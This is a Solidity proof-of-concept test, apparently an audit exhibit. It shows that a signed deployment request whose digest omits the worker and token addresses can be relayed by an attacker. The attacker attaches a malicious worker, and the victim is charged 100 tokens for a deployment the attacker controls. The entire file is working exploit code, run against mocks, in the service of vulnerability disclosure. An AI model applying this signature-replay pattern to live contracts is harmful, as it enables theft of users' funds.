// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_447_L07_r1 is ExhibitHarness {
    address constant FEE_WALLET = 0x7D8be0Dd8915E3511fFDDABDD631812be824f578;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // victim prepares a paid agent creation via the WithSig flow
        uint256 victimPk = 0xA11CE;
        address victim = vm.addr(victimPk);
        _victim(victim);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = 0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980;
        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";

        // victim signs the digest that (per code) omits privateWorkerAddress and tokenAddress
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // attacker relayer submits the signature with a malicious private worker
        address attackerRelayer = makeAddr("relayer");
        address maliciousWorker = makeAddr("maliciousWorker");
        _attacker(attackerRelayer);

        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.prank(attackerRelayer);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, maliciousWorker, url, address(mockToken), sig
        );

        // victim's payment was pulled for a deployment assigned to the attacker's worker
        uint256 victimAfter = mockToken.balanceOf(victim);
        assertTrue(victimBefore - victimAfter == 100e18, "victim not charged");
        assertTrue(
            blueprint.requestDeploymentStatus(requestID).deployWorkerAddr == maliciousWorker,
            "request not assigned to malicious worker"
        );
        assertEq(uint256(blueprint.requestDeploymentStatus(requestID).status), 2, "status not Pickup"); // Pickup
    }
}
